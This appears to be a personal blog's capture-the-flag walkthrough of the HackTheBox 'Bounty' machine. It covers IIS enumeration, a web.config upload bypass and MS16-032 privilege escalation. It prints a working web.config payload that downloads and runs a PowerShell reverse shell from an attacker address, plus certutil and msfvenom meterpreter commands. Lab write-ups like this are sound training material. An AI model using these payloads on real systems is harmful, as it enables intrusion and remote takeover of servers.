---
title: "Hackthebox Bounty Walkthrough"
description: "Hackthebox Bounty Walkthrough"
date: 2026-12-20 22:14:37 +0530
categories: [Walkthrough]
tags: [hackthebox,Bounty,Walkthrough,Windows]
image :
    path : /assets/img/bounty/banner.png
---

- Bounty is a Windows Easy Level Machine . we abuse an upload page that forgets to block `web.config` files to get code execution , land as a low privileged user , and then use the `MS16-032` kernel exploit to get `SYSTEM` .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB/Bounty]
â””â”€$ nmap -sVC -p- 10.10.10.93 --min-rate=5000      
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 7.5
|_http-title: Bounty
Service Info: OS: Windows
```

![](/assets/img/bounty/20250624181700.png)

![](/assets/img/bounty/20250624181708.png)

![](/assets/img/bounty/20250626080416.png)

- only port `80` , a Microsoft IIS 7.5 server with a page titled "Bounty" . i do some content discovery , and because IIS can leak short (8.3) file names i also run `shortscan` to find hidden files .

![](/assets/img/bounty/20250626092723.png)

![](/assets/img/bounty/20250626092745.png)

![](/assets/img/bounty/20250626093945.png)

- this leads me to `transfer.aspx` , an upload page . it lets you upload files but it filters out the obvious executable extensions like `.aspx` and `.asp` , so a straight web shell upload is blocked .

![](/assets/img/bounty/20250626093859.png)

![](/assets/img/bounty/20250626094931.png)

![](/assets/img/bounty/20250626095247.png)

![](/assets/img/bounty/20250626094905.png)

![](/assets/img/bounty/20250626094055.png)

## <span style="color: DarkSalmon;"><b># Exploitation â€” web.config RCE</b></span>
-----

- the bypass here is uploading a `web.config` file . on IIS a `web.config` can itself contain ASP classic code that gets executed , so even though scripts are filtered , `.config` is allowed through . i craft a `web.config` that runs a powershell one liner to pull down and execute Nishang's `Invoke-PowerShellTcp.ps1` reverse shell .

```
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule"
              scriptProcessor="%windir%\system32\inetsrv\asp.dll"
              resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      ...
   </system.webServer>
</configuration>
<%@ Language=VBScript %>
<%
  call Server.CreateObject("WSCRIPT.SHELL").Run("cmd.exe /c powershell.exe -c iex(new-object net.webclient).downloadstring('http://10.10.14.5/Invoke-PowerShellTcp.ps1')")
%>
```

![](/assets/img/bounty/20250626121746.png)

![](/assets/img/bounty/20250626121912.png)

- i upload it and then just request the file to trigger execution

```
http://10.10.10.93/uploadedfiles/web.config
```

![](/assets/img/bounty/20250626121846.png)

![](/assets/img/bounty/20250626122421.png)

![](/assets/img/bounty/20250626122617.png)

- my listener catches a shell as the user `merlin` , and the user flag is on his desktop .

![](/assets/img/bounty/20250626122852.png)

![](/assets/img/bounty/20250626122919.png)

![](/assets/img/bounty/20250626182828.png)

```
 C:\Users\merlin\Desktop> type user.txt
3a40e4f58c91a857b7ce259e702c88a7
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- checking the patch level , this Windows Server 2008 R2 box is missing updates , so it is vulnerable to `MS16-032` (the secondary logon handle privilege escalation) . i upload the exploit , download a meterpreter payload with `certutil` to run as SYSTEM , and fire it off .

```
certutil.exe -urlcache -f http://10.0.0.5/40564.exe bad.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.4 LPORT=4343 -f exe -o reverse.exe
```

![](/assets/img/bounty/20250626122852.png)

![](/assets/img/bounty/20250626131208.png)

![](/assets/img/bounty/20250626131233.png)

![](/assets/img/bounty/20250626131246.png)

![](/assets/img/bounty/20250626125924.png)

![](/assets/img/bounty/20250626131304.png)

- the exploit abuses `MS16-032` to run our payload as SYSTEM , and the new session comes back with full privileges . grab the root flag

```
C:\Users\Administrator\Desktop>type root.txt
9aef03aa023e7b795c5d43b77474ac8a
```

- and that's Bounty done . the `web.config` upload trick is a really neat one to have in your toolkit for IIS boxes , and MS16-032 is a reliable go-to on unpatched 2008 R2 .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
